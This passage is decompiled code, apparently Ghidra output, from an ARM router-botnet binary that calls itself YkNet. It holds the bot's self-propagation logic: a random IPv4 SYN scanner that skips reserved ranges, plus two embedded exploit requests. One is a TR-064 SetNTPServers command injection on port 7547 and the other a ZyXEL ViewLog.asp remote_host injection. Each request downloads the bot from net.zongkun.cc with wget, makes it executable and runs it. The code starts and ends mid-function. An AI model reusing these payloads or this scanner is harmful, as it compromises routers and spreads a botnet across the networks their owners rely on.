                             "POST /UD/act?1 HTTP/1.1\r\nHost: 127.0.0.1:7547\r\nUser-Agent: r00ts3c-owned-you\r\nSOAPAction: urn:dslforum-org:service:Time:1#SetNTPServers\r\nContent-Type: text/xml\r\nContent-Length: 632\r\n<?xml version=\"1.0\"?><SOAP-ENV:Envelope xmlns:SOAP-ENV=\"http://schemas.xmlsoap.org/soap/envelope/\" SOAP-ENV:encodingStyle=\"http://schemas.xmlsoap.org/soap/encoding/\"> <SOAP-ENV:Body>  <u:SetNTPServers xmlns:u=\"urn:dslforum-org:service:Time:1\">   <NewNTPServer1>`cd /tmp;wget http://net.zongkun.cc/HtgywqfUW1oeznWgpKPksPQTK69WyT6AqtmipfUMo9mJageutPOG1AelELkh698s -O YkNet.mips; chmod 777 YkNet.mips; ./YkNet.mips tr.selfrep`</NewNTPServer1>   <NewNTPServer2></NewNTPServer2>   <NewNTPServer3></NewNTPServer3>   <NewNTPServer4></NewNTPServer4>   <NewNTPServer5></NewNTPServer5>  </u:SetNTPServers> </SOAP-ENV:Body></SOAP-ENV:Envelope>"
                            );
                uVar10 = puVar8[iVar2 * 0x1d6];
                uVar7 = FUN_0001fbbc(iVar4);
                FUN_00038424(uVar10,iVar4,uVar7,0x4000,puVar13);
                FUN_0001fcb0(iVar4,0x400);
                FUN_0001fcb0(puVar6 + 6,0x33e);
                goto LAB_0001f9ec;
              }
              iVar4 = (int)puVar6 + 0x356;
              FUN_0001fc40(iVar4,
                           "POST /UD/act?1 HTTP/1.1\r\nHost: 127.0.0.1:7547\r\nUser-Agent: r00ts3c-owned-you\r\nSOAPAction: urn:dslforum-org:service:Time:1#SetNTPServers\r\nContent-Type: text/xml\r\nContent-Length: 632\r\n<?xml version=\"1.0\"?><SOAP-ENV:Envelope xmlns:SOAP-ENV=\"http://schemas.xmlsoap.org/soap/envelope/\" SOAP-ENV:encodingStyle=\"http://schemas.xmlsoap.org/soap/encoding/\"> <SOAP-ENV:Body>  <u:SetNTPServers xmlns:u=\"urn:dslforum-org:service:Time:1\">   <NewNTPServer1>`cd /tmp;wget http://net.zongkun.cc/HtgywqfUW1oeznWgpKPksPQTK69WyT6AqtmipfUMo9mJageutPOG1AelELkh698s -O YkNet.mips; chmod 777 YkNet.mips; ./YkNet.mips tr.selfrep`</NewNTPServer1>   <NewNTPServer2></NewNTPServer2>   <NewNTPServer3></NewNTPServer3>   <NewNTPServer4></NewNTPServer4>   <NewNTPServer5></NewNTPServer5>  </u:SetNTPServers> </SOAP-ENV:Body></SOAP-ENV:Envelope>"
                          );
              uVar10 = puVar8[iVar2 * 0x1d6];
              uVar7 = FUN_0001fbbc(iVar4);
              FUN_00038424(uVar10,iVar4,uVar7,0x4000,puVar13);
              FUN_0001fcb0(iVar4,0x400);
              FUN_0001fcb0(puVar6 + 6,0x33e);
              FUN_00035324(puVar8[iVar2 * 0x1d6]);
              FUN_0001f0d4(puVar6);
              uVar7 = 3;
            }
            else {
LAB_0001f9ec:
              FUN_00035324(puVar8[iVar2 * 0x1d6]);
              puVar8[iVar2 * 0x1d6] = 0xffffffff;
              uVar7 = 0;
            }
            puVar6[2] = uVar7;
          }
        }
        local_734 = local_734 + 1;
      } while (local_734 < 0x13e);
LAB_0001f3fc:
      iVar2 = *local_758;
    } while (iVar2 == local_740);
  } while( true );
}

// ---- FUN_0001fbbc @ 0001fbbc ----

int FUN_0001fbbc(char *param_1)

{
  int iVar1;
  
  if (*param_1 != '\0') {
    iVar1 = FUN_00031e30(param_1 + 1);
    return iVar1 + 1;
  }
  return 0;
}

// ---- FUN_0001fbe0 @ 0001fbe0 ----

void FUN_0001fbe0(char *param_1)

{
  char cVar1;
  int iVar2;
  char *pcVar3;
  char *pcVar4;
  char *pcVar5;
  char *pcVar6;
  
  if (*param_1 == '\0') {
    return;
  }
  iVar2 = FUN_00031e30(param_1 + 1);
  if (iVar2 == 0) {
    return;
  }
  pcVar6 = param_1 + iVar2 + 1;
  pcVar3 = param_1 + -1;
  do {
    pcVar4 = pcVar3 + 1;
    cVar1 = *pcVar4;
    pcVar6 = pcVar6 + -1;
    pcVar5 = pcVar3 + (2 - (int)param_1);
    *pcVar4 = *pcVar6;
    *pcVar6 = cVar1;
    pcVar3 = pcVar4;
  } while ((int)pcVar5 < (int)(param_1 + iVar2 + (-1 - (int)pcVar4)));
  return;
}

// ---- FUN_0001fc40 @ 0001fc40 ----

void FUN_0001fc40(int param_1,byte *param_2)

{
  uint uVar1;
  int iVar2;
  byte *pbVar3;
  byte *pbVar4;
  
  pbVar4 = param_2 + 1;
  uVar1 = (uint)*param_2;
  if (uVar1 != 0) {
    iVar2 = FUN_00031e30(pbVar4);
    uVar1 = iVar2 + 1;
  }
  pbVar3 = (byte *)(param_1 + -1);
  while( true ) {
    pbVar3 = pbVar3 + 1;
    *pbVar3 = pbVar4[-1];
    if (pbVar4 == param_2 + uVar1 + 1) break;
    pbVar4 = pbVar4 + 1;
  }
  return;
}

// ---- FUN_0001fc8c @ 0001fc8c ----

void FUN_0001fc8c(int param_1,undefined1 *param_2,int param_3)

{
  undefined1 *puVar1;
  undefined1 *puVar2;
  undefined1 *puVar3;
  
  if (param_3 == 0) {
    return;
  }
  puVar1 = (undefined1 *)(param_1 + -1);
  puVar3 = param_2;
  do {
    puVar2 = puVar3 + 1;
    puVar1 = puVar1 + 1;
    *puVar1 = *puVar3;
    puVar3 = puVar2;
  } while (puVar2 != param_2 + param_3);
  return;
}

// ---- FUN_0001fcb0 @ 0001fcb0 ----

void FUN_0001fcb0(undefined4 param_1,int param_2)

{
  if (param_2 == 0) {
    return;
  }
  FUN_00031a70(param_1,0);
  return;
}

// ---- FUN_0001fcc0 @ 0001fcc0 ----

uint FUN_0001fcc0(byte *param_1,int param_2)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  byte *pbVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  bool bVar8;
  undefined8 uVar9;
  
  do {
    pbVar4 = param_1;
    param_1 = pbVar4 + 1;
    uVar3 = (uint)*pbVar4;
    bVar8 = 0x1f < uVar3;
    if (uVar3 != 0x20) {
      bVar8 = uVar3 != 9;
    }
  } while (!bVar8 || (uVar3 == 0x20 || uVar3 == 10));
  bVar8 = false;
  if (uVar3 == 0x2d) {
    uVar3 = (uint)*param_1;
    bVar8 = true;
    param_1 = pbVar4 + 2;
    uVar5 = 0x80000000;
  }
  else {
    uVar5 = 0x7fffffff;
    if (uVar3 == 0x2b) {
      uVar3 = (uint)*param_1;
      param_1 = pbVar4 + 2;
    }
  }
  uVar9 = FUN_00020ea0(uVar5,param_2);
  iVar6 = 0;
  uVar7 = 0;
  do {
    uVar1 = uVar3 - 0x30;
    if (9 < uVar1) {
      if (0x19 < (uVar3 & 0xffffffdf) - 0x41) {
LAB_0001fda4:
        if ((iVar6 != -1) && (uVar5 = uVar7, bVar8)) {
          uVar5 = -uVar7;
        }
        return uVar5;
      }
      if ((uVar3 - 0x41 & 0xff) < 0x1a) {
        iVar2 = 0x37;
      }
      else {
        iVar2 = 0x57;
      }
      uVar1 = uVar3 - iVar2;
    }
    if (param_2 <= (int)uVar1) goto LAB_0001fda4;
    if (((uint)uVar9 < uVar7 || iVar6 < 0) ||
       ((int)((ulonglong)uVar9 >> 0x20) < (int)uVar1 && uVar7 == (uint)uVar9)) {
      iVar6 = -1;
    }
    else {
      uVar7 = uVar7 * param_2 + uVar1;
      iVar6 = 1;
    }
    uVar3 = (uint)*param_1;
    param_1 = param_1 + 1;
  } while( true );
}

// ---- FUN_0001fdd4 @ 0001fdd4 ----

undefined2 * FUN_0001fdd4(uint param_1,uint param_2,undefined2 *param_3)

{
  int iVar1;
  uint uVar2;
  uint uVar3;
  undefined1 *puVar4;
  int iVar5;
  bool bVar6;
  longlong lVar7;
  undefined1 auStack_70 [39];
  undefined1 auStack_49 [33];
  undefined1 local_28 [4];
  int local_24;
  
  local_24 = *DAT_0001ff00;
  if (param_3 != (undefined2 *)0x0) {
    if (param_1 == 0) {
      *param_3 = 0x30;
    }
    else {
      uVar3 = param_1 >> 0x1f;
      if (param_2 != 10) {
        uVar3 = 0;
      }
      puVar4 = local_28 + 1;
      if (uVar3 != 0) {
        param_1 = -param_1;
      }
      local_28[1] = 0;
      if (uVar3 != 0) {
        uVar3 = 1;
      }
      iVar1 = 0x20;
      do {
        iVar5 = iVar1;
        lVar7 = FUN_00020ea0(param_1,param_2);
        iVar1 = (int)((ulonglong)lVar7 >> 0x20);
        if (lVar7 < 0xa00000000) {
          uVar2 = iVar1 + 0x30;
        }
        else {
          uVar2 = iVar1 + 0x37;
        }
        bVar6 = param_2 <= param_1;
        puVar4 = puVar4 + -1;
        *puVar4 = (char)uVar2;
        param_1 = (uint)lVar7;
        iVar1 = iVar5 + -1;
      } while (bVar6);
      if (uVar3 == 0) {
        iVar1 = 0;
        if ((uVar2 & 0xff) != 0) {
          iVar1 = FUN_00031e30(auStack_49 + iVar5 + 2);
          iVar1 = iVar1 + 1;
        }
        FUN_00031520(param_3,auStack_49 + iVar5 + 1,iVar1 + 1);
      }
      else {
        auStack_49[iVar5] = 0x2d;
        iVar1 = FUN_00031e30(auStack_49 + iVar5 + 1);
        FUN_00031520(param_3,auStack_49 + iVar5,iVar1 + 2);
      }
    }
  }
  if (local_24 == *DAT_0001ff00) {
    return param_3;
  }
  FUN_00038940();
}

// ---- FUN_0001ff04 @ 0001ff04 ----

int FUN_0001ff04(byte *param_1,int param_2,byte *param_3)

{
  int iVar1;
  uint uVar2;
  uint uVar3;
  byte *pbVar4;
  int iVar6;
  byte *pbVar5;
  
  uVar3 = (uint)*param_3;
  if (uVar3 == 0) {
    iVar1 = 0;
  }
  else {
    iVar1 = FUN_00031e30(param_3 + 1);
    iVar1 = iVar1 + 1;
  }
  if (0 < param_2) {
    iVar6 = 0;
    pbVar5 = param_1;
    while( true ) {
      pbVar4 = pbVar5 + 1;
      uVar2 = (uint)*pbVar5;
      if (uVar2 - 0x41 < 0x1a) {
        uVar2 = uVar2 | 0x60;
      }
      if (uVar3 - 0x41 < 0x1a) {
        uVar3 = uVar3 | 0x60;
      }
      if (uVar2 == uVar3) {
        iVar6 = iVar6 + 1;
        if (iVar6 == iVar1) {
          return (int)pbVar4 - (int)param_1;
        }
      }
      else {
        iVar6 = 0;
      }
      if (pbVar4 == param_1 + param_2) break;
      uVar3 = (uint)param_3[iVar6];
      pbVar5 = pbVar4;
    }
  }
  return -1;
}

// ---- FUN_0001ffa0 @ 0001ffa0 ----

void FUN_0001ffa0(void)

{
  undefined4 *puVar1;
  int iVar2;
  undefined4 uVar3;
  undefined4 extraout_r1;
  undefined4 uVar4;
  undefined8 uVar5;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  uint local_14;
  
  local_14 = *DAT_00020050;
  local_28 = 0x10;
  puVar1 = (undefined4 *)FUN_0002165c();
  *puVar1 = 0;
  uVar5 = FUN_00038790(2,2,0);
  uVar4 = (undefined4)((ulonglong)uVar5 >> 0x20);
  iVar2 = (int)uVar5;
  if (iVar2 == -1) {
    uVar3 = 0;
  }
  else {
    local_20 = 0x8080808;
    local_24 = 0x35000002;
    FUN_00037fa0(iVar2,&local_24,0x10);
    FUN_00038070(iVar2,&local_24,&local_28);
    FUN_00035324(iVar2);
    uVar3 = local_20;
    uVar4 = extraout_r1;
  }
  if ((local_14 ^ *DAT_00020050) != 0) {
    FUN_00038940(uVar3,uVar4,local_14 ^ *DAT_00020050,0);
  }
  return;
}

// ---- FUN_00020054 @ 00020054 ----

char * FUN_00020054(char *param_1,int param_2,undefined4 param_3)

{
  char cVar1;
  int iVar2;
  char *pcVar3;
  int iVar4;
  
  iVar4 = 0;
  pcVar3 = param_1;
  while( true ) {
    iVar2 = FUN_00035f2c(param_3,pcVar3,1);
    if (iVar2 != 1) {
      if (iVar4 == 0) {
        param_1 = (char *)0x0;
      }
      return param_1;
    }
    iVar4 = iVar4 + 1;
    if (param_2 <= iVar4) break;
    cVar1 = *pcVar3;
    pcVar3 = pcVar3 + 1;
    if (cVar1 == '\n') {
      return param_1;
    }
  }
  return param_1;
}

// ---- FUN_000200bc @ 000200bc ----

void FUN_000200bc(int *param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  undefined4 local_24;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  int local_14;
  
  local_14 = *DAT_000201c0;
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  local_18 = 0;
  if (*param_1 != -1) {
    FUN_00035324(*param_1,param_2,0);
  }
  iVar1 = FUN_00038790(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    FUN_0001fcb0(param_1 + 6,0x400);
    iVar1 = *param_1;
    uVar2 = FUN_000353dc(iVar1,3,0);
    FUN_000353dc(iVar1,4,uVar2 | 0x800);
    local_20 = param_1[3];
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    param_1[1] = DAT_00097790;
    local_24 = CONCAT22(*(ushort *)(param_1 + 4),2);
    if (1 < param_1[2] - 2U) {
      uVar2 = 1;
    }
    if (1 < param_1[2] - 2U) {
      param_1[2] = uVar2;
    }
    FUN_00037fa0(*param_1,&local_24,0x10);
  }
  if (local_14 == *DAT_000201c0) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_000201c4 @ 000201c4 ----

void FUN_000201c4(undefined4 param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  char *pcVar3;
  
  iVar1 = FUN_0003826c();
  if (iVar1 < 1) {
    return;
  }
  pcVar2 = (char *)(param_2 + -1);
  pcVar3 = pcVar2 + iVar1;
  do {
    pcVar2 = pcVar2 + 1;
    if (*pcVar2 == '\0') {
      *pcVar2 = 'A';
    }
  } while (pcVar2 != pcVar3);
  return;
}

// ---- FUN_000201fc @ 000201fc ----
void FUN_000201fc(undefined4 param_1,undefined4 param_2)

{
  undefined2 uVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  int *piVar5;
  undefined4 *puVar6;
  undefined4 *puVar7;
  int iVar8;
  uint uVar9;
  undefined4 uVar10;
  undefined4 uVar11;
  undefined4 *puVar12;
  uint uVar13;
  int unaff_r8;
  uint *puVar14;
  undefined1 *unaff_r11;
  undefined4 *puVar15;
  int *local_75c;
  uint local_74c;
  int local_748;
  uint local_744;
  uint local_740;
  int local_73c;
  int local_734;
  int local_730;
  undefined4 local_72c;
  undefined4 local_728;
  undefined4 uStack_724;
  undefined4 local_720;
  undefined4 uStack_71c;
  uint auStack_718 [32];
  undefined4 local_698;
  undefined4 local_694;
  undefined4 local_690;
  undefined4 local_68c;
  undefined1 auStack_618 [9];
  char local_60f;
  uint local_60c;
  int local_608;
  short local_604;
  ushort local_602;
  uint local_5fc;
  byte local_5f7;
  int local_2c;
  
  local_2c = *DAT_00020cac;
  local_734 = 0;
  DAT_000977c0 = FUN_00033878(param_1,param_2,0);
  if (0 < DAT_000977c0 || DAT_000977c0 == -1) {
    if (local_2c != *DAT_00020cac) {
      FUN_00038940();
    }
    return;
  }
  FUN_0001c098();
  DAT_0009a6e8 = FUN_0001ffa0();
  FUN_0001c384();
  DAT_00097790 = FUN_000330ec(0);
  DAT_0009a6e0 = (undefined4 *)FUN_000300c0(0x100,0xc00);
  puVar6 = DAT_0009a6e0 + 0x30000;
  puVar7 = DAT_0009a6e0;
  do {
    puVar7[2] = 0;
    puVar15 = puVar7 + 0x300;
    *puVar7 = 0xffffffff;
    puVar7 = puVar15;
  } while (puVar6 != puVar15);
  local_734 = 0x100;
  uVar2 = FUN_00038790(2,3,6);
  DAT_000977bc = uVar2;
  if (uVar2 != 0xffffffff) {
    uVar3 = FUN_000353dc(uVar2,3,0);
    FUN_000353dc(uVar2,4,uVar3 | 0x800);
    local_734 = 1;
    iVar4 = FUN_000385e0(DAT_000977bc,0,3,&local_734,4);
    if (iVar4 == 0) {
      do {
        uVar2 = FUN_0001c3dc();
        local_74c = uVar2 & 0xffff;
      } while (((uVar2 & 0xff) << 8 | uVar2 >> 8 & 0xff) < 0x400);
      unaff_r11 = &DAT_00097794;
      DAT_00097794 = 0x45;
      DAT_00097796 = 0x2800;
      DAT_00097798 = FUN_0001c3dc();
      DAT_000977a8 = (undefined2)uVar2;
      uVar2 = 0x18409;
      DAT_000977b4 = DAT_000977b4 & 0xf | 0x50;
      DAT_0009779c = 0x640;
      DAT_000977aa = 0x5000;
      DAT_000977b6 = FUN_0001c3dc();
      DAT_000977b5 = DAT_000977b5 | 2;
      local_75c = &DAT_00097790;
      local_744 = 0x2000009d;
      local_73c = 0x66666667;
      goto LAB_000203e8;
    }
    FUN_00035324(DAT_000977bc);
  }
  FUN_00022258(0);
  do {
    local_734 = 0;
    do {
      local_698 = 0;
      local_694 = 0;
      local_690 = 0;
      local_68c = 0;
      uVar1 = FUN_0001c3dc();
      iVar4 = DAT_0009a6e8;
      *(undefined2 *)(unaff_r11 + 4) = uVar1;
      *(int *)(unaff_r11 + 0xc) = iVar4;
      do {
        do {
          while( true ) {
            uVar3 = FUN_0001c3dc();
            uVar13 = uVar3 & 0xff;
            if (0x10 < uVar13) break;
            if ((uVar2 >> uVar13 & 1) == 0) {
              uVar9 = (uVar3 << 0x10) >> 0x18;
LAB_00020784:
              if (uVar9 < 0x40 || uVar13 != 100) {
                if (uVar13 != 0xa9 || uVar9 != 0xff) {
                  if (uVar9 < 0x12 || uVar13 != 0xc6) {
                    if (uVar13 < 0xe0) {
                      if (uVar13 < 0x38) {
                        if (uVar13 < 0x1a) {
                          if (0x10 < uVar13 - 6) goto LAB_000207a8;
                          uVar13 = 0x6008c0 >> uVar13;
                        }
                        else {
                          uVar13 = local_744 >> (uVar13 - 0x1a & 0xff);
                        }
                        if ((uVar13 & 1) == 0) goto LAB_000207a8;
                      }
                      else if (1 < (uVar13 + 0x2a & 0xff)) goto LAB_000207a8;
                    }
                  }
                  else if (0x13 < uVar9) goto LAB_000207a8;
                }
              }
              else if (0x7e < uVar9) goto LAB_000207a8;
            }
          }
        } while (((uVar13 == 0x38) || (uVar13 == 0x7f)) ||
                (uVar9 = (uVar3 << 0x10) >> 0x18, uVar13 == 0xc0 && uVar9 == 0xa8));
        if (uVar9 < 0x10 || uVar13 != 0xac) goto LAB_00020784;
      } while (uVar9 < 0x20);
LAB_000207a8:
      uVar13 = uVar3 >> 0x18;
      iVar4 = thunk_FUN_0002257c();
      switch(iVar4 + ((int)((longlong)local_73c * (longlong)iVar4 >> 0x22) - (iVar4 >> 0x1f)) * -10)
      {
      case 0:
        local_740 = uVar13 << 0x18 | (uVar3 >> 0x10 & 0xff) << 0x10 | (uVar3 >> 8 & 0xff) << 8 |
                    0xa9;
        break;
      case 1:
        local_740 = uVar13 << 0x18 | (uVar3 >> 0x10 & 0xff) << 0x10 | (uVar3 >> 8 & 0xff) << 8 |
                    0x50;
        break;
      case 2:
        local_740 = uVar13 << 0x18 | (uVar3 >> 0x10 & 0xff) << 0x10 | (uVar3 >> 8 & 0xff) << 8 |
                    0x56;
        break;
      case 3:
        local_740 = uVar13 << 0x18 | (uVar3 >> 0x10 & 0xff) << 0x10 | (uVar3 >> 8 & 0xff) << 8 |
                    0xb2;
        break;
      case 4:
        local_740 = uVar13 << 0x18 | (uVar3 >> 0x10 & 0xff) << 0x10 | (uVar3 >> 8 & 0xff) << 8 |
                    0xd5;
        break;
      case 5:
        local_740 = uVar13 << 0x18 | (uVar3 >> 0x10 & 0xff) << 0x10 | (uVar3 >> 8 & 0xff) << 8 |
                    0x53;
        break;
      case 6:
        local_740 = uVar13 << 0x18 | (uVar3 >> 0x10 & 0xff) << 0x10 | (uVar3 >> 8 & 0xff) << 8 | 200
        ;
        break;
      case 7:
        local_740 = uVar13 << 0x18 | (uVar3 >> 0x10 & 0xff) << 0x10 | (uVar3 >> 8 & 0xff) << 8 |
                    0xb5;
        break;
      case 8:
        local_740 = uVar13 << 0x18 | (uVar3 >> 0x10 & 0xff) << 0x10 | (uVar3 >> 8 & 0xff) << 8 |
                    0x52;
        break;
      case 9:
        local_740 = uVar13 << 0x18 | (uVar3 >> 0x10 & 0xff) << 0x10 | (uVar3 >> 8 & 0xff) << 8 |
                    0xce;
      }
      *(uint *)(unaff_r11 + 0x10) = local_740;
      *(undefined2 *)(unaff_r11 + 10) = 0;
      uVar1 = FUN_00012e74(unaff_r11,0x14);
      iVar4 = DAT_00020cb0;
      *(undefined2 *)(unaff_r11 + 10) = uVar1;
      *(undefined4 *)(unaff_r11 + 0x18) = *(undefined4 *)(unaff_r11 + 0x10);
      *(undefined2 *)(unaff_r11 + 0x16) = 0x5000;
      *(undefined2 *)(unaff_r11 + 0x24) = 0;
      uVar1 = FUN_00012ed4(iVar4 + -0x14,iVar4,0x1400,0x14);
      *(undefined2 *)(unaff_r11 + 0x24) = uVar1;
      local_694 = *(undefined4 *)(unaff_r11 + 0x10);
      local_698 = CONCAT22(*(undefined2 *)(unaff_r11 + 0x16),2);
      FUN_000384fc(DAT_000977bc,unaff_r11,0x28,0x4000,&local_698,0x10);
      local_734 = local_734 + 1;
      local_748 = unaff_r8;
    } while (local_734 < 0x400);
    do {
      iVar4 = 0;
      piVar5 = (int *)FUN_0002165c();
      while( true ) {
        do {
          *piVar5 = 0;
          uVar3 = FUN_00038344(DAT_000977bc,auStack_618,0x5ea,0x4000,0,0);
          puVar7 = DAT_0009a6e0;
          if (((int)uVar3 < 1) || (*piVar5 == 0xb)) goto LAB_00020514;
        } while ((((uVar3 < 0x28) || ((local_608 != DAT_0009a6e8 || (local_60f != '\x06')))) ||
                 (local_604 != 0x5000)) ||
                ((((local_602 != local_74c || ((local_5f7 & 0x12) != 0x12)) ||
                  ((local_5f7 & 5) != 0)) ||
                 (uVar3 = (local_5fc << 0x18 | (local_5fc >> 8 & 0xff) << 0x10 |
                           (local_5fc >> 0x10 & 0xff) << 8 | local_5fc >> 0x18) - 1,
                 local_60c !=
                 (uVar3 * 0x1000000 | (uVar3 >> 8 & 0xff) << 0x10 | (uVar3 >> 0x10 & 0xff) << 8 |
                 uVar3 >> 0x18)))));
        if (0xff < iVar4) break;
        puVar6 = DAT_0009a6e0 + iVar4 * 0x300;
        while (puVar6[2] != 0) {
          iVar4 = iVar4 + 1;
          puVar6 = puVar6 + 0x300;
          if (iVar4 == 0x100) goto LAB_00020514;
        }
        puVar6[3] = local_60c;
        *(undefined2 *)(puVar6 + 4) = 0x5000;
        FUN_000200bc();
      }
LAB_00020514:
      FUN_00031a70(auStack_718,0,0x80);
      FUN_00031a70(&local_698,0,0x80);
      uVar13 = 0;
      uVar3 = 0;
      local_734 = 0;
      do {
        puVar14 = puVar7 + local_734 * 0x300;
        if (puVar14[2] != 0) {
          if (*local_75c - puVar14[1] < 6) {
            if (puVar14[2] - 1 < 3) {
              iVar4 = FUN_000387b0();
              uVar9 = *puVar14;
              if ((int)uVar13 < (int)uVar9) {
                uVar13 = uVar9;
              }
              (&local_698)[iVar4] = (&local_698)[iVar4] | 1 << (uVar9 & 0x1f);
            }
            else {
              iVar4 = FUN_000387b0();
              uVar9 = *puVar14;
              if ((int)uVar3 < (int)uVar9) {
                uVar3 = uVar9;
              }
              auStack_718[iVar4] = auStack_718[iVar4] | 1 << (uVar9 & 0x1f);
            }
          }
          else {
            FUN_00035324(puVar7[local_734 * 0x300]);
            *puVar14 = 0xffffffff;
            puVar14[2] = 0;
            FUN_0001fcb0(puVar14 + 6,0x400);
          }
        }
        local_734 = local_734 + 1;
        puVar7 = DAT_0009a6e0;
      } while (local_734 < 0x100);
      if ((int)uVar3 < (int)uVar13) {
        uVar3 = uVar13;
      }
      local_720 = 0;
      uStack_71c = 0;
      local_728 = 1;
      uStack_724 = 0;
      FUN_00037220(uVar3 + 1,auStack_718,&local_698,0,&local_728);
      iVar4 = FUN_000330ec(0);
      local_734 = 0;
      *local_75c = iVar4;
      do {
        iVar4 = local_734;
        puVar7 = DAT_0009a6e0;
        puVar6 = DAT_0009a6e0 + local_734 * 0x300;
        if (DAT_0009a6e0[local_734 * 0x300] != -1) {
          iVar8 = FUN_000387b0();
          if (((&local_698)[iVar8] & 1 << (puVar7[iVar4 * 0x300] & 0x1f)) == 0) {
LAB_000206c8:
            iVar8 = FUN_000387b0();
            if (((auStack_718[iVar8] & 1 << (puVar7[iVar4 * 0x300] & 0x1f)) != 0) &&
               (puVar6[2] != 0)) {
              puVar15 = puVar6 + 6;
              do {
                if (puVar6[5] == 0x400) {
                  FUN_000317c0(puVar15,puVar6 + 0x16,0x3c0);
                  puVar6[5] = 0x3c0;
                }
                *piVar5 = 0;
                iVar8 = FUN_000201c4(*puVar6,(int)puVar15 + puVar6[5],0x400 - puVar6[5],0x4000);
                if (iVar8 == 0) {
                  *piVar5 = 0x68;
LAB_00020a38:
                  if (puVar6[2] != 2) {
                    FUN_00035324(*puVar6);
                    puVar7[iVar4 * 0x300] = 0xffffffff;
                    puVar6[2] = 0;
                    FUN_0001fcb0(puVar15,0x400);
                    break;
                  }
                  FUN_00035324(*puVar6);
                  FUN_000200bc(puVar6);
                }
                else {
                  if (iVar8 == -1) {
                    if (*piVar5 != 0xb) goto LAB_00020a38;
                    break;
                  }
                  puVar6[5] = puVar6[5] + iVar8;
                  puVar6[1] = *local_75c;
                  iVar8 = FUN_0001fbbc(puVar15);
                  *(undefined1 *)((int)puVar6 + iVar8 + 0x18) = 0;
                }
              } while (puVar6[2] != 0);
            }
          }
          else {
            puVar15 = &local_72c;
            local_72c = 4;
            local_730 = 0;
            iVar8 = FUN_00038090();
            if (iVar8 == 0 && local_730 == 0) {
              if (puVar6[2] != 2) {
                if (puVar6[2] != 3) {
                  puVar6[2] = 2;
                  goto LAB_000206c8;
                }
                FUN_00035324(puVar7[iVar4 * 0x300]);
                goto LAB_00020900;
              }
              puVar12 = puVar6 + 0x106;
              FUN_0001fc40(puVar12,
                           "POST /cgi-bin/ViewLog.asp HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: keep-alive\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\nUser-Agent: r00ts3c-owned-you\r\nContent-Length: 299\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\n remote_submit_Flag=1&remote_syslog_Flag=1&RemoteSyslogSupported=1&LogFlag=0&remote_host=%3bcd+/tmp;wget+http://net.zongkun.cc/ax1fTUCN5iyx7ARj584fO7RKbp8k3B2nvUDxeUPrOReAxE2m0ziuhjdjBBr3Bewm+-O+YkNet.arm7;chmod+777+YkNet.arm7;./YkNet.arm7+zyxel.selfrep;rm+-rf+YkNet.arm7%3b%23&remoteSubmit=Save\r\n\r\n"
                          );
              uVar10 = puVar7[iVar4 * 0x300];
              uVar11 = FUN_0001fbbc(puVar12);
              FUN_00038424(uVar10,puVar12,uVar11,0x4000,puVar15);
              FUN_0001fcb0(puVar12,0x7e8);
              FUN_0001fcb0(puVar6 + 6,0x400);
              FUN_00035324(puVar7[iVar4 * 0x300]);
              FUN_000200bc(puVar6);
              uVar11 = 3;
            }
            else {
              FUN_00035324(puVar7[iVar4 * 0x300]);
LAB_00020900:
              puVar7[iVar4 * 0x300] = 0xffffffff;
              uVar11 = 0;
            }
            puVar6[2] = uVar11;
          }
        }
        local_734 = local_734 + 1;
      } while (local_734 < 0x100);
LAB_000203e8:
      unaff_r8 = *local_75c;
    } while (unaff_r8 == local_748);
  } while( true );
}

// ---- FUN_00020cb4 @ 00020cb4 ----

ulonglong FUN_00020cb4(uint param_1,uint param_2)

{
  uint uVar1;
  int iVar2;
  bool bVar3;
  bool bVar4;
  bool bVar5;
  bool bVar6;
  bool bVar7;
  bool bVar8;
  bool bVar9;
  bool bVar10;
  bool bVar11;
  bool bVar12;
  bool bVar13;
  bool bVar14;
  bool bVar15;
  bool bVar16;
  bool bVar17;
  bool bVar18;
  bool bVar19;
  bool bVar20;
  bool bVar21;
  bool bVar22;
  bool bVar23;
  bool bVar24;
  bool bVar25;
  bool bVar26;
  bool bVar27;
  bool bVar28;
  bool bVar29;
  bool bVar30;
  bool bVar31;
  bool bVar32;
  bool bVar33;
  ulonglong uVar34;
  
  if (param_2 - 1 == 0) {
    return CONCAT44(param_2,param_1);
  }
  if (param_2 == 0) {
    uVar1 = FUN_0002185c(8);
    return (ulonglong)uVar1;
  }
  if (param_1 <= param_2) {
    return CONCAT44(param_2,(uint)(param_1 == param_2));
  }
  if ((param_2 & param_2 - 1) == 0) {
    return CONCAT44(param_2,param_1 >> (0x1fU - LZCOUNT(param_2) & 0xff));
  }
  iVar2 = 0x1f - (LZCOUNT(param_2) - LZCOUNT(param_1));
  if (iVar2 == 0) {
    bVar3 = param_2 << 0x1f <= param_1;
    if (bVar3) {
      param_1 = param_1 + param_2 * -0x80000000;
    }
    bVar4 = param_2 << 0x1e <= param_1;
    if (bVar4) {
      param_1 = param_1 + param_2 * -0x40000000;
    }
    bVar5 = param_2 << 0x1d <= param_1;
    if (bVar5) {
      param_1 = param_1 + param_2 * -0x20000000;
    }
    bVar6 = param_2 << 0x1c <= param_1;
    if (bVar6) {
      param_1 = param_1 + param_2 * -0x10000000;
    }
    bVar7 = param_2 << 0x1b <= param_1;
    if (bVar7) {
      param_1 = param_1 + param_2 * -0x8000000;
    }
    bVar8 = param_2 << 0x1a <= param_1;
    if (bVar8) {
      param_1 = param_1 + param_2 * -0x4000000;
    }
    bVar9 = param_2 << 0x19 <= param_1;
    if (bVar9) {
      param_1 = param_1 + param_2 * -0x2000000;
    }
    bVar10 = param_2 << 0x18 <= param_1;
    if (bVar10) {
      param_1 = param_1 + param_2 * -0x1000000;
    }
    bVar11 = param_2 << 0x17 <= param_1;
    if (bVar11) {
      param_1 = param_1 + param_2 * -0x800000;
    }
    bVar12 = param_2 << 0x16 <= param_1;
    if (bVar12) {
